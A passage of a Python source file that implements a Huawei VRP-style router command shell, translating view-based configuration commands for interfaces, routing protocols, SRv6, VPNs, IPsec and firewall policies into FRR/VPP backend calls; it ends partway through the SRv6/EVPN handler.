"""华为 VRP 风格命令行。视图可切换，配置下发到 FRR / VPP / 扩展引擎。"""

from __future__ import annotations

import argparse
import json
import os
import shlex
import sys
from pathlib import Path

from . import cmdtree, frrmap
from .backend import CommandError, LiveBackend
from .node import Node, prefix_len
from .profile import FeatureDisabled, load_profile


class Shell:
    def __init__(self, node: Node):
        self.node = node
        self.stack = ["user"]
        self.ctx: dict = {}

    @property
    def view(self) -> str:
        return self.stack[-1]

    def prompt(self) -> str:
        name = self.node.sysname
        v = self.view
        if v == "user":
            return f"<{name}>"
        if v == "system":
            return f"[{name}]"
        if v == "interface":
            return f"[{name}-{self.ctx.get('if', 'if')}]"
        if v == "ospf":
            return f"[{name}-ospf-{self.ctx.get('ospf', '1')}]"
        if v == "ospf-area":
            return f"[{name}-ospf-{self.ctx.get('ospf', '1')}-area-{self.ctx.get('area')}]"
        if v == "bgp":
            return f"[{name}-bgp]"
        if v == "bgp-af":
            return f"[{name}-bgp-af-{self.ctx.get('bgp_af', 'ipv4')}]"
        if v == "isis":
            return f"[{name}-isis-{self.ctx.get('isis')}]"
        if v == "acl":
            return f"[{name}-acl-{self.ctx.get('acl')}]"
        if v == "srv6":
            return f"[{name}-segment-routing-ipv6]"
        if v == "locator":
            return f"[{name}-locator-{self.ctx.get('locator')}]"
        if v == "vpn":
            return f"[{name}-vpn-instance-{self.ctx.get('vrf')}]"
        if v == "vpn-af":
            return f"[{name}-vpn-instance-{self.ctx.get('vrf')}-af-ipv4]"
        if v == "sr-sl":
            return f"[{name}-segment-routing-ipv6-segment-list-{self.ctx.get('sl')}]"
        if v == "te-policy":
            return f"[{name}-segment-routing-ipv6-policy-{self.ctx.get('te')}]"
        if v == "te-cp":
            return f"[{name}-segment-routing-ipv6-policy-{self.ctx.get('te')}-path]"
        if v == "bgp-evpn":
            return f"[{name}-bgp-af-evpn]"
        if v == "route-policy":
            return f"[{name}-route-policy]"
        if v == "bfd":
            return f"[{name}-bfd]"
        if v == "bfd-sess":
            return f"[{name}-bfd-{self.ctx.get('bfd')}]"
        return f"[{name}-{v}]"

    def run_lines(self, lines: list[str], source: str = "cli") -> str:
        out = []
        for raw in lines:
            line = raw.strip()
            if not line or line.startswith("#") or line.startswith("!"):
                continue
            text = self.execute(line, source=source)
            if text:
                out.append(text)
            if text == "__EXIT__":
                break
        return "\n".join(out)

    def execute(self, line: str, source: str = "cli") -> str:
        try:
            result = self._execute(line)
        except FeatureDisabled as exc:
            result = f"Error: {exc.detail}"
        except (CommandError, ValueError) as exc:
            result = f"Error: {exc}"
        if result != "__EXIT__":
            self._after(line, result or "", source)
        return result

    def _after(self, line: str, result: str, source: str) -> None:
        self.node.audit(source, line, result)
        if result.startswith("Error:"):
            return
        if line == "save" or line.startswith("display") or line.startswith("diagnose"):
            return
        self.node.applied_cli.append(line)
        self.node.save()

    # ----- VRP 在线帮助 / 补全 / 缩写 -----
    def gview(self, view: str | None = None) -> str | None:
        return frrmap.gen_view(view or self.view, self.ctx)

    def help(self, line: str) -> str:
        """line 以 ? 结尾：dis? 列关键字，display ? 列下一级"""
        return cmdtree.format_help(cmdtree.help_lines(self.view, line, self.gview()))

    def complete(self, line: str) -> list[str]:
        return cmdtree.complete(self.view, line, self.gview())

    def _resolve(self, line: str) -> tuple[str, str]:
        """在当前视图展开缩写；当前视图不认识时按 VRP 习惯到上级视图找，找到就退回那一级执行。"""
        text, err = cmdtree.expand(self.view, line, self.gview())
        if not err:
            return text, ""
        if self.view in ("user",):
            return line, err
        for depth in range(len(self.stack) - 2, 0, -1):
            parent = self.stack[depth]
            ptext, perr = cmdtree.expand(parent, line, self.gview(parent))
            if not perr:
                self.stack = self.stack[: depth + 1]
                return ptext, ""
        return line, err

    def _execute(self, line: str) -> str:
        if line in ("help",):
            return self._help()
        if line.endswith("?"):
            return self.help(line)
        line, err = self._resolve(line)
        if err:
            return err
        gen = self._gen_exec(line)
        if gen is not None:
            return gen
        if line == "save":
            self.node.write_startup()
            return "Info: 当前配置已写入启动配置，重启后按此恢复"
        if line in ("screen-length 0", "screen-length 0 temporary"):
            return ""
        if line == "return" or line == "end":
            self.stack = ["user"]
            return ""
        if line == "quit" or line == "exit":
            if len(self.stack) > 1:
                self.stack.pop()
                return ""
            return "__EXIT__"
        if line == "system-view":
            if self.view != "user":
                return "Error: 已经在系统视图或更深视图，先 quit/return"
            self.stack.append("system")
            return ""
        if line.startswith("display "):
            return self._display(line[len("display ") :].strip())
        if line.startswith("ping ") and self.view == "user":
            return self._ping(shlex.split(line)[1:])
        if line.startswith("diagnose"):
            return self._diagnose(line)
        if self.view == "user":
            return "Error: 请先进入 system-view"
        return self._config(line)

    def _config(self, line: str) -> str:
        parts = shlex.split(line)
        if not parts:
            return ""
        handled = self._srv6_evpn(parts)
        if handled is not None:
            if not handled.startswith("Error:"):
                self.node.save()
            return handled
        if parts[0] == "sysname" and len(parts) >= 2:
            self.node.sysname = parts[1]
            self.node.save()
            return ""
        if parts[0] == "interface" and len(parts) >= 2:
            spec = self.node.ensure_if(parts[1])
            self.ctx["if"] = spec["huawei"]
            self.ctx["spec"] = spec
            self.stack.append("interface")
            self.node.save()
            return ""
        if self.view == "interface":
            return self._if_cmd(parts)
        if parts[:2] == ["ip", "route-static"] and len(parts) >= 5:
            pref = 60
            if "preference" in parts:
                pref = int(parts[parts.index("preference") + 1])
            nh = parts[4]
            if not nh[0].isdigit():
                # ip route-static 网段 掩码 出接口 [下一跳]
                spec = self.node.ensure_if(nh)
                rest = [x for x in parts[5:] if x != "preference" and not x.isdigit() or "." in x]
                gw = rest[0] if rest else ""
                self.node.add_route_if("ipv4", parts[2], parts[3], spec, gw, pref)
                self.node.save()
                return ""
            self.node.add_route("ipv4", parts[2], parts[3], nh, pref)
            self.node.save()
            return ""
        if parts[:2] == ["ipv6", "route-static"] and len(parts) >= 5:
            self.node.add_route("ipv6", parts[2], parts[3], parts[4], 60)
            self.node.save()
            return ""
        if parts[:3] == ["undo", "ip", "route-static"] and len(parts) >= 6:
            cidr = parts[3] if "/" in parts[3] else f"{parts[3]}/{prefix_len(parts[4])}"
            self.node.undo_route("ipv4", cidr, parts[5])
            self.node.save()
            return ""
        if parts[0] == "ospf" and len(parts) == 2 and self.view == "system":
            if self.node.ospf is None:
                self.node.set_ospf(parts[1], "0.0.0.0")
            self.ctx["ospf"] = parts[1]
            self.stack.append("ospf")
            return ""
        if parts[0] == "undo" and len(parts) >= 3 and parts[1] in ("ospf", "bgp", "isis"):
            return self._undo_proto(parts[1], parts[2])
        if parts[:3] == ["undo", "ipv6", "route-static"] and len(parts) >= 6:
            self.node.undo_route("ipv6", f"{parts[3]}/{parts[4]}", parts[5])
            self.node.save()
            return ""
        if self.view == "ospf" and parts[0] == "router-id":
            self.node.set_ospf(self.ctx.get("ospf", "1"), parts[1])
            self.node.save()
            return ""
        if self.view == "ospf" and parts[0] == "import-route":
            self.node.ospf_import(parts[1])
            self.node.save()
            return ""
        if self.view == "ospf" and parts[:2] == ["undo", "import-route"]:
            self.node.ospf_import(parts[2], undo=True)
            self.node.save()
            return ""
        if self.view == "ospf" and parts[0] == "silent-interface":
            spec = self.node.ensure_if(parts[1])
            self.node.backend.frr_set("router ospf", f"passive-interface {spec['linux']}", "exit")
            self.node.save()
            return ""
        if self.view == "ospf-area" and parts[:2] == ["undo", "network"]:
            from .node import wildcard_to_cidr
            cidr = wildcard_to_cidr(parts[2], parts[3])
            area = self.ctx.get("area", "0.0.0.0")
            if self.node.ospf:
                self.node.ospf["networks"] = [n for n in self.node.ospf["networks"] if n["cidr"] != cidr]
            self.node.backend.frr_set("router ospf", f"no network {cidr} area {area}", "exit")
            self.node.save()
            return ""
        if self.view == "bgp" and parts[:2] in (["ipv4-family", "unicast"], ["ipv6-family", "unicast"]):
            self.ctx["bgp_af"] = "ipv6" if parts[0] == "ipv6-family" else "ipv4"
            self.stack.append("bgp-af")
            return ""
        if self.view == "bgp" and parts[:2] == ["ipv4-family", "vpn-instance"]:
            self.ctx["bgp_af"] = "vpn-" + parts[2]
            self.stack.append("bgp-af")
            return ""
        if self.view == "bgp" and parts[:2] == ["undo", "peer"]:
            self.node.undo_bgp_peer(parts[2])
            self.node.save()
            return ""
        if self.view == "bgp" and parts[0] == "peer" and len(parts) >= 3 and parts[2] != "as-number":
            return self._bgp_peer_attr(parts)
        if self.view == "bgp-af":
            return self._bgp_af(parts)
        if self.view == "isis" and parts[:2] == ["cost-style", "wide"]:
            self.node.backend.frr_set(f"router isis {self.ctx['isis']}", "metric-style wide", "exit")
            return ""
        if self.view == "isis" and parts[0] == "import-route":
            self.node.isis_import(parts[1])
            self.node.save()
            return ""
        if self.view == "isis" and parts[:2] == ["undo", "import-route"]:
            self.node.isis_import(parts[2], undo=True)
            self.node.save()
            return ""
        if parts[0] == "ospf" and len(parts) >= 4 and parts[2] == "router-id":
            self.node.set_ospf(parts[1], parts[3])
            self.ctx["ospf"] = parts[1]
            self.stack.append("ospf")
            self.node.save()
            return ""
        if parts[0] == "ospfv3":
            self.node.require("ospfv3")
            return "OSPFv3 已启用"
        if self.view == "ospf" and parts[0] == "area":
            self.ctx["area"] = parts[1]
            self.stack.append("ospf-area")
            return ""
        if self.view == "ospf-area" and parts[0] == "network" and len(parts) >= 3:
            self.node.ospf_network(parts[1], parts[2], self.ctx.get("area", "0.0.0.0"))
            self.node.save()
            return ""
        if parts[0] == "bgp" and len(parts) >= 2 and parts[1].isdigit():
            if self.node.bgp and self.node.bgp.get("asn") == parts[1]:
                # 再次进入 BGP 视图不改已有 router-id
                self.ctx["bgp"] = parts[1]
                self.stack.append("bgp")
                return ""
            rid = "10.0.0.1"
            self.node.set_bgp(parts[1], rid)
            self.ctx["bgp"] = parts[1]
            self.stack.append("bgp")
            self.node.save()
            return ""
        if self.view == "bgp" and parts[0] == "router-id":
            self.node.set_bgp(self.node.bgp["asn"], parts[1])
            self.node.save()
            return ""
        if self.view == "bgp" and parts[0] == "peer" and "as-number" in parts:
            self.node.bgp_peer(parts[1], parts[3])
            self.node.save()
            return ""
        if parts[0] == "isis" and len(parts) >= 2:
            self.ctx["isis"] = parts[1]
            self.stack.append("isis")
            return ""
        if self.view == "isis" and parts[0] == "network-entity":
            self.ctx["net"] = parts[1]
            return ""
        if self.view == "isis" and parts[0] == "is-level":
            self.node.set_isis(self.ctx["isis"], self.ctx.get("net", "49.0001.0000.0000.0001.00"), parts[1])
            self.node.save()
            return ""
        if parts[0] == "rip":
            self.node.set_rip(parts[1] if len(parts) > 1 else "1", "10.0.0.0/8")
            self.node.save()
            return ""
        if parts[0] == "vlan" and len(parts) >= 2 and parts[1].isdigit():
            self.node.set_vlan(parts[1])
            self.ctx["vlan"] = parts[1]
            self.stack.append("vlan")
            self.node.save()
            return ""
        if self.view == "vlan" and parts[0] == "description":
            self.node.set_vlan(self.ctx["vlan"], " ".join(parts[1:]).strip('"'))
            self.node.save()
            return ""
        if parts[:2] == ["ip", "vpn-instance"]:
            self.ctx["vrf"] = parts[2]
            self.stack.append("vpn")
            return ""
        if self.view == "vpn" and parts[0] == "route-distinguisher":
            self.node.set_vrf(self.ctx["vrf"], parts[1])
            self.node.save()
            return ""
        if self.view == "vpn" and parts[0] in ("ipv4-family", "ipv6-family"):
            self.stack.append("vpn-af")
            return ""
        if parts[0] == "acl" and len(parts) >= 2:
            self.ctx["acl"] = parts[-1]
            self.stack.append("acl")
            return ""
        if self.view == "acl" and parts[0] == "rule":
            return self._acl_rule(parts)
        if parts[:2] == ["evpn", "vni"] and "mac" in parts and "interface" in parts:
            spec = self.node.ensure_if(parts[parts.index("interface") + 1])
            self.node.add_l2_evpn(
                int(parts[2]),
                parts[parts.index("rd") + 1],
                parts[parts.index("rt") + 1],
                parts[parts.index("mac") + 1],
                spec,
            )
            self.node.save()
            return ""
        if parts[:2] == ["segment-routing", "ipv6"] or parts == ["segment-routing"]:
            self.node.require("srv6")
            self.stack.append("srv6")
            return ""
        if self.view == "srv6" and parts[0] == "locator":
            self.ctx["locator"] = parts[1]
            self.stack.append("locator")
            return ""
        if self.view == "locator" and parts[0] == "prefix":
            self.node.set_locator(self.ctx["locator"], parts[1], int(parts[2]) if len(parts) > 2 else 64)
            self.node.save()
            return ""
        if self.view == "srv6" and parts[0] == "policy":
            # policy NAME endpoint IPV6 color N binding-sid SID next SID
            name = parts[1]
            endpoint = parts[parts.index("endpoint") + 1]
            color = int(parts[parts.index("color") + 1])
            bsid = parts[parts.index("binding-sid") + 1]
            nxt = parts[parts.index("next") + 1]
            self.node.add_srv6_policy(name, endpoint, color, bsid, nxt)
            self.node.save()
            return ""
        if self.view == "srv6" and parts[:2] == ["steer", "l3"]:
            self.node.steer_srv6(parts[2], parts[parts.index("policy") + 1])
            self.node.save()
            return ""
        if self.view == "locator" and parts[0] == "opcode":
            vpn = ""
            if "vpn-instance" in parts:
                vpn = parts[parts.index("vpn-instance") + 1]
            self.node.add_opcode(parts[1], parts[2], vpn)
            self.node.save()
            return ""
        if parts[0] == "bfd" and len(parts) == 1:
            self.stack.append("bfd")
            return ""
        if self.view == "bfd" and parts[0] == "session":
            # session NAME peer IP interface IF
            self.ctx["bfd"] = parts[1]
            self.ctx["bfd_peer"] = parts[3]
            self.ctx["bfd_if"] = parts[5]
            self.ctx["bfd_tx"] = 100
            self.ctx["bfd_rx"] = 100
            self.ctx["bfd_mult"] = 3
            self.stack.append("bfd-sess")
            return ""
        if self.view == "bfd-sess" and parts[0] in ("min-tx-interval", "min-rx-interval", "detect-multiplier"):
            if parts[0] == "min-tx-interval":
                self.ctx["bfd_tx"] = int(parts[1])
            elif parts[0] == "min-rx-interval":
                self.ctx["bfd_rx"] = int(parts[1])
            else:
                self.ctx["bfd_mult"] = int(parts[1])
            spec = self.node.ensure_if(self.ctx["bfd_if"])
            self.node.add_bfd(
                self.ctx["bfd"], self.ctx["bfd_peer"], spec,
                self.ctx["bfd_tx"], self.ctx["bfd_rx"], self.ctx["bfd_mult"],
            )
            self.node.save()
            return ""
        if parts[:2] == ["apn", "instance"]:
            self.node.require("apn")
            self.ctx["apn"] = parts[2]
            self.ctx["apn_id"] = int(parts[4]) if len(parts) >= 5 and parts[3] == "id" else 1
            self.stack.append("apn")
            from .engine import ApnInstance

            self.node.engine.add_apn(ApnInstance(self.ctx["apn"], self.ctx["apn_id"]))
            self.node.save()
            return ""
        if self.view == "apn" and parts[0] == "match":
            inst = self.node.engine.apn[self.ctx["apn"]]
            if "destination" in parts:
                inst.dst = parts[parts.index("destination") + 1]
            if "source" in parts:
                inst.src = parts[parts.index("source") + 1]
            if "protocol" in parts:
                inst.proto = parts[parts.index("protocol") + 1]
            if "dest-port" in parts:
                inst.dport = int(parts[parts.index("dest-port") + 1])
            self.node.save()
            return ""
        if parts[:2] == ["ifit", "instance"]:
            self.node.require("ifit")
            self.ctx["ifit"] = parts[2]
            self.stack.append("ifit")
            return ""
        if self.view == "ifit" and parts[0] == "period":
            self.ctx["ifit_period"] = int(parts[1])
            return ""
        if self.view == "ifit" and parts[0] == "flow":
            from .engine import IfitInstance

            def grab(flag, default=""):
                return parts[parts.index(flag) + 1] if flag in parts else default

            inst = IfitInstance(
                name=self.ctx["ifit"],
                vpn=grab("vpn", "vpn1"),
                interface=grab("interface", "GE0/0/0"),
                src=grab("source"),
                dst=grab("destination"),
                proto=int(grab("protocol", "17")),
                sport=int(grab("source-port", "0")),
                dport=int(grab("dest-port", "0")),
                period=int(self.ctx.get("ifit_period", 10)),
                e2e=True,
                hop=True,
            )
            self.node.engine.add_ifit(inst)
            self.node.save()
            return ""
        if parts[0] == "telemetry" and parts[1] == "sample-interval":
            self.node.telemetry_interval(int(parts[2]))
            self.node.save()
            return ""
        if parts[:2] == ["snmp-agent", "community"]:
            self.node.require("snmp")
            self.node.snmp_community = parts[-1]
            self.node.save()
            return ""
        if parts[:2] == ["info-center", "loghost"]:
            self.node.require("syslog")
            self.node.syslog.append(parts[2])
            self.node.note(f"syslog host {parts[2]}")
            self.node.save()
            return ""
        if parts[:2] == ["ntp-service", "unicast-server"]:
            self.node.ntp_server = parts[2]
            self.node.save()
            return ""
        if parts == ["netconf"]:
            self.node.require("netconf")
            self.node.netconf = True
            self.node.save()
            return ""
        if parts[:2] == ["dns", "resolve"]:
            self.node.require("dns")
            self.node.dns["enabled"] = True
            self.node.save()
            return ""
        if parts[:2] == ["dns", "server"]:
            self.node.require("dns")
            self.node.dns["servers"].append(parts[2])
            self.node.save()
            return ""
        if parts == ["dhcp", "enable"]:
            self.node.require("dhcp")
            self.node.dhcp["enabled"] = True
            self.node.save()
            return ""
        if parts[:2] == ["ip", "pool"]:
            self.node.require("dhcp")
            self.ctx["pool"] = parts[2]
            self.node.dhcp["pools"].setdefault(parts[2], {})
            self.stack.append("pool")
            self.node.save()
            return ""
        if self.view == "pool" and parts[0] == "network":
            pool = self.node.dhcp["pools"][self.ctx["pool"]]
            pool["network"] = parts[1]
            pool["mask"] = parts[3] if len(parts) > 3 else "255.255.255.0"
            self.node.save()
            return ""
        if self.view == "pool" and parts[0] == "gateway-list":
            self.node.dhcp["pools"][self.ctx["pool"]]["gateway"] = parts[1]
            self.node.save()
            return ""
        if parts[:2] == ["ipsec", "proposal"]:
            self.node.require("ipsec")
            self.ctx["proposal"] = parts[2]
            self.ctx["prop"] = {"encryption": "aes-gcm-128", "mode": "tunnel"}
            self.stack.append("ipsec-proposal")
            return ""
        if self.view == "ipsec-proposal":
            prop = self.ctx.setdefault("prop", {"encryption": "aes-gcm-128", "mode": "tunnel"})
            if parts[:2] == ["encapsulation-mode", "tunnel"]:
                prop["mode"] = "tunnel"
            elif parts[:2] == ["encapsulation-mode", "transport"]:
                prop["mode"] = "transport"
            elif parts[0] == "esp" and parts[1] == "encryption-algorithm":
                prop["encryption"] = parts[2]
            elif parts[0] == "transform":
                prop["transform"] = parts[1]
            elif parts[:2] == ["tunnel", "local"]:
                prop["local"] = parts[2]
            elif parts[:2] == ["tunnel", "remote"]:
                prop["remote"] = parts[2]
            self.node.ipsec_proposal(self.ctx["proposal"], **prop)
            self.node.save()
            return ""
        if parts[:2] == ["ike", "proposal"]:
            self.node.require("ipsec")
            self.ctx["ike"] = parts[2]
            self.stack.append("ike")
            return ""
        if self.view == "ike":
            self.node.note("ike " + line)
            self.node.save()
            return ""
        if parts[:2] == ["ipsec", "policy"]:
            self.ctx["ipsec_policy"] = parts[2]
            self.node.add_ipsec_policy(parts[2], self.ctx.get("proposal", "1"))
            self.stack.append("ipsec-policy")
            self.node.save()
            return ""
        if self.view == "ipsec-policy" and parts[0] == "proposal":
            self.node.add_ipsec_policy(self.ctx["ipsec_policy"], parts[1])
            self.node.save()
            return ""
        if parts[:2] == ["nat66", "static"]:
            local = parts[parts.index("local") + 1]
            external = parts[parts.index("external") + 1]
            self.node.add_nat66(local, external)
            self.node.save()
            return ""
        if parts[:2] == ["nat64", "prefix"]:
            self.ctx["nat64_prefix"] = parts[2]
            self.ctx["nat64_plen"] = int(parts[3]) if len(parts) > 3 else 96
            return ""
        if parts[:2] == ["nat64", "pool"]:
            self.node.add_nat64(
                self.ctx.get("nat64_prefix", "64:ff9b::"),
                int(self.ctx.get("nat64_plen", 96)),
                parts[2],
                parts[3],
            )
            self.node.save()
            return ""
        if parts[:2] == ["firewall", "zone"]:
            self.node.require("secpolicy")
            self.ctx["zone"] = parts[2]
            self.node.engine.zones.setdefault(parts[2], [])
            self.stack.append("zone")
            self.node.save()
            return ""
        if self.view == "zone" and parts[:2] == ["add", "interface"]:
            self.node.engine.zones.setdefault(self.ctx["zone"], []).append(parts[2])
            self.node.save()
            return ""
        if parts[0] == "time-range" and "from" in parts and "to" in parts:
            self.node.require("secpolicy")
            self.node.engine.time_ranges[parts[1]] = {
                "from": parts[parts.index("from") + 1],
                "to": parts[parts.index("to") + 1],
            }
            self.node.save()
            return ""
        if parts == ["security-policy"]:
            self.node.require("secpolicy")
            self.stack.append("secpolicy")
            return ""
        if self.view == "secpolicy" and parts[:2] == ["rule", "name"]:
            self.ctx["rule"] = parts[2]
            self.stack.append("sec-rule")
            return ""
        if self.view == "sec-rule":
            rule = self.ctx.setdefault("secrule", {"name": self.ctx.get("rule", "rule")})
            if parts[0] == "source-zone":
                rule["src_zone"] = parts[1]
            elif parts[0] == "destination-zone":
                rule["dst_zone"] = parts[1]
            elif parts[0] == "source-address":
                rule["src_addr"] = parts[1]
            elif parts[0] == "destination-address":
                rule["dst_addr"] = parts[1]
            elif parts[0] == "source-ipv6":
                rule["src6"] = parts[1]
            elif parts[0] == "destination-ipv6":
                rule["dst6"] = parts[1]
            elif parts[0] == "service":
                rule["service"] = parts[1]
            elif parts[0] == "application":
                rule["application"] = parts[1]
            elif parts[0] == "time-range":
                rule["time_range"] = parts[1]
            elif parts[0] == "mac-address":
                rule["mac"] = parts[1]
            elif parts[0] == "action":
                rule["action"] = parts[1]
            from .engine import SecurityPolicy

            self.node.engine.policies = [
                p for p in self.node.engine.policies if getattr(p, "name", None) != rule["name"]
            ]
            self.node.engine.policies.append(SecurityPolicy(
                name=rule["name"],
                src_zone=rule.get("src_zone", "any"),
                dst_zone=rule.get("dst_zone", "any"),
                action=rule.get("action", "permit"),
                src_addr=rule.get("src_addr", "any"),
                dst_addr=rule.get("dst_addr", "any"),
                src6=rule.get("src6", ""),
                dst6=rule.get("dst6", ""),
                service=rule.get("service", "any"),
                application=rule.get("application", ""),
                time_range=rule.get("time_range", ""),
                mac=rule.get("mac", ""),
            ))
            self.node.save()
            return ""
        if parts[:2] == ["ztna", "policy"]:
            self.ctx["ztna"] = parts[2]
            self.ctx["ztna_body"] = {"name": parts[2], "users": [], "min_score": 0, "action": "permit", "dest": "any"}
            self.stack.append("ztna")
            return ""
        if self.view == "ztna":
            body = self.ctx["ztna_body"]
            if parts[0] == "user":
                body["users"].append(parts[1])
            elif parts[0] == "min-score":
                body["min_score"] = int(parts[1])
            elif parts[0] == "action":
                body["action"] = parts[1]
            self.node.add_ztna(body)
            self.node.save()
            return ""
        if parts == ["ips", "enable"]:
            n = self.node.enable_ips()
            self.node.save()
            return f"Info: IPS 引擎已加载示例签名 {n} 条（目标库 {self.node.engine.capability()['ips_target']}，feed 未挂载）"
        if parts == ["alg", "enable"]:
            self.node.require("alg")
            self.node.note("alg enabled")
            self.node.save()
            return ""
        if parts[0] == "tilfa" or (parts[:3] == ["srv6", "ti-lfa", "enable"]):
            self.node.require("tilfa")
            return ""
        if "vpn-frr" in line:
            self.node.require("vpn_frr")
            return ""
        return f"Error: 无法识别的命令: {line}"

    def _if_cmd(self, parts: list[str]) -> str:
        spec = self.ctx["spec"]
        if parts[0] == "description":
            self.node.set_description(spec, " ".join(parts[1:]).strip('"'))
        elif parts[:2] == ["ip", "address"] and parts[2] != "dhcp-alloc":
            self.node.set_ipv4(spec, parts[2], parts[3])
        elif parts[:3] == ["ip", "address", "dhcp-alloc"]:
            self.node.require("dhcp")
            self.node.ifs[spec["huawei"]]["dhcp"] = "client"
        elif parts[:2] == ["ipv6", "address"]:
            token = parts[2]
            if "/" in token:
                addr, plen = token.split("/")
            else:
                addr, plen = token, parts[3]
            self.node.set_ipv6(spec, addr, int(plen))
        elif parts[:3] == ["undo", "ip", "address"]:
            self.node.undo_ipv4(spec)
        elif parts == ["undo", "description"]:
            self.node.set_description(spec, "")
        elif parts == ["ipv6", "enable"]:
            self.node.require("ipv6")
            self.node.backend.vpp_ok(f"enable ip6 interface {spec['vpp']}")
        elif parts[0] == "ospf" and len(parts) >= 3:
            sub = parts[1:]
            if sub[0] == "network-type":
                self.node.ospf_if(spec, "network " + ("point-to-point" if sub[1] == "p2p" else "broadcast"))
            elif sub[:2] == ["timer", "hello"]:
                self.node.ospf_if(spec, f"hello-interval {sub[2]}")
            elif sub[:2] == ["timer", "dead"]:
                self.node.ospf_if(spec, f"dead-interval {sub[2]}")
            elif sub[0] == "cost":
                self.node.ospf_if(spec, f"cost {sub[1]}")
            else:
                return f"Error: 接口视图无法识别: {' '.join(parts)}"
        elif parts[:2] == ["isis", "cost"]:
            self.node.isis_if(spec, f"metric {parts[2]}")
        elif parts[:3] == ["isis", "circuit-type", "p2p"]:
            self.node.isis_if(spec, "network point-to-point")
        elif parts == ["shutdown"]:
            self.node.set_admin(spec, False)
        elif parts == ["undo", "shutdown"]:
            self.node.set_admin(spec, True)
        elif parts[0] == "mtu":
            self.node.set_mtu(spec, int(parts[1]))
        elif parts[0] == "speed":
            self.node.set_speed_duplex(spec, parts[1], None)
        elif parts[0] == "duplex":
            self.node.set_speed_duplex(spec, None, parts[1])
        elif parts[:3] == ["dot1q", "termination", "vid"]:
            self.node.set_dot1q(spec, int(parts[3]))
        elif parts[:2] == ["qos", "car"]:
            cir = int(parts[parts.index("cir") + 1])
            pir = int(parts[parts.index("pir") + 1]) if "pir" in parts else cir
            self.node.qos_car(spec, cir, pir)
        elif parts[0] == "bandwidth":
            kbps = int(parts[1])
            self.node.qos_car(spec, kbps, kbps)
            self.node.ifs[spec["huawei"]]["bandwidth"] = kbps
        elif parts[:2] == ["isis", "enable"]:
            self.node.isis_enable_if(spec, parts[2])
        elif parts[:2] == ["ipsec", "policy"]:
            self.node.require("ipsec")
            self.node.ifs[spec["huawei"]]["ipsec_policy"] = parts[2]
        elif parts[:2] == ["dhcp", "select"]:
            self.node.require("dhcp")
            self.node.ifs[spec["huawei"]]["dhcp"] = "server"
        else:
            return f"Error: 接口视图无法识别: {' '.join(parts)}"
        self.node.save()
        return ""

    def _undo_proto(self, proto: str, ident: str) -> str:
        n = self.node
        if proto == "ospf":
            n.ospf = None
            n.backend.frr_set("no router ospf")
        elif proto == "bgp":
            n.bgp = None
            n.backend.frr_set(f"no router bgp {ident}")
        elif proto == "isis":
            n.isis = None
            n.backend.frr_set(f"no router isis {ident}")
        n.save()
        return ""

    def _bgp_peer_attr(self, parts: list[str]) -> str:
        ip, what = parts[1], parts[2]
        n = self.node
        if what == "description":
            n.bgp_peer_attr(ip, "description " + " ".join(parts[3:]).strip('"'))
        elif what == "connect-interface":
            spec = n.ensure_if(parts[3])
            n.bgp_peer_attr(ip, f"update-source {spec['linux']}")
        elif what == "ebgp-max-hop":
            n.bgp_peer_attr(ip, "ebgp-multihop" + (f" {parts[3]}" if len(parts) > 3 else ""))
        elif what == "timer" and "keepalive" in parts and "hold" in parts:
            ka = parts[parts.index("keepalive") + 1]
            hold = parts[parts.index("hold") + 1]
            n.bgp_peer_attr(ip, f"timers {ka} {hold}")
        elif what == "password" and len(parts) >= 5:
            n.bgp_peer_attr(ip, f"password {parts[4]}")
        else:
            return f"Error: 无法识别的 peer 属性: {' '.join(parts)}"
        n.save()
        return ""

    def _gen_exec(self, line: str) -> str | None:
        """原生命令树没有、由 FRR 命令生成的华为命令：还原成 FRR 命令经 vtysh 执行"""
        tokens = line.split()
        m = cmdtree.walk(self.view, tokens, self.gview())
        node = m.node
        if not m.ok or node is None or not node.terminal or node.native or not node.gen:
            return None
        idx, hw = node.gen[0]
        frr_cmd = frrmap.render(idx, hw, m.expanded, area=self.ctx.get("area", ""))
        b = self.node.backend
        if frrmap.is_show(idx):
            return frrmap.translate_error(b.vtysh(frr_cmd), line)
        if self.view == "user":
            return "Error: 请先进入 system-view"
        ctx_lines = frrmap.frr_context(self.node, self.view, self.ctx)
        try:
            out = b.frr_set(*ctx_lines, frr_cmd)
        except CommandError as exc:
            return frrmap.translate_error(str(exc), line)
        new_view = frrmap.entering(self.view, line)
        if new_view:
            if new_view == "keychain":
                self.ctx["keychain"] = tokens[-1]
            elif new_view == "keychain-key":
                self.ctx["key"] = tokens[-1]
            elif new_view == "nexthop-group":
                self.ctx["nhg"] = tokens[-1]
            elif new_view == "bfd-profile":
                self.ctx["bfd_profile"] = tokens[-1]
            self.stack.append(new_view)
        self.node.gen_lines.append({"ctx": ctx_lines, "frr": frr_cmd, "hw": line})
        self.node.save()
        return frrmap.translate_error(out, line) if out.strip().startswith("%") else ""

    def _srv6_evpn(self, parts: list[str]) -> str | None:
        """L3EVPN/L3VPN over SRv6（BE/TE）相关华为命令。不是这些命令返回 None。"""
        n = self.node
        v = self.view
        undo = parts[0] == "undo"
        b = parts[1:] if undo else parts
        if not b:
            return None

        def arg(key: str, default: str = "") -> str:
            return b[b.index(key) + 1] if key in b and b.index(key) + 1 < len(b) else default

        # ---- VPN 实例
        if v == "system" and b[:2] == ["ip", "vpn-instance"] and len(b) >= 3 and not undo:
            n.vpn_instance(b[2])
            self.ctx["vrf"] = b[2]
            self.stack.append("vpn")
            return ""
        if v in ("vpn", "vpn-af") and b[0] == "ipv4-family" and not undo:
            self.stack.append("vpn-af")
            return ""
        if v in ("vpn", "vpn-af") and b[0] == "route-distinguisher" and len(b) >= 2:
            n.vpn_rd(self.ctx["vrf"], "" if undo else b[1])
            return ""
        if v in ("vpn", "vpn-af") and b[0] == "vpn-target" and len(b) >= 2:
            rts = [x for x in b[1:] if ":" in x]
            direction = next((x for x in b[1:] if x in ("both", "export-extcommunity", "import-extcommunity")), "both")
            n.vpn_target(self.ctx["vrf"], rts, direction, evpn="evpn" in b)
            return ""
        if v == "vpn-af" and b[:2] == ["import", "route-policy"] and len(b) >= 3:
            n.vpn_import_policy(self.ctx["vrf"], "" if undo else b[2])
            return ""
        # ---- 接口
        if v == "interface" and b[:3] == ["ip", "binding", "vpn-instance"] and len(b) >= 4:
            n.bind_vpn(self.ctx["spec"], b[3])
            return "Info: 接口绑定 VPN 后原 IP 地址已删除，请重新配置"
        if v == "interface" and b[:3] == ["isis", "ipv6", "enable"]:
            pid = b[3] if len(b) > 3 else (n.isis or {}).get("id", "1")
            n.isis_ipv6_if(self.ctx["spec"], pid)
            return ""
        # ---- segment-routing ipv6
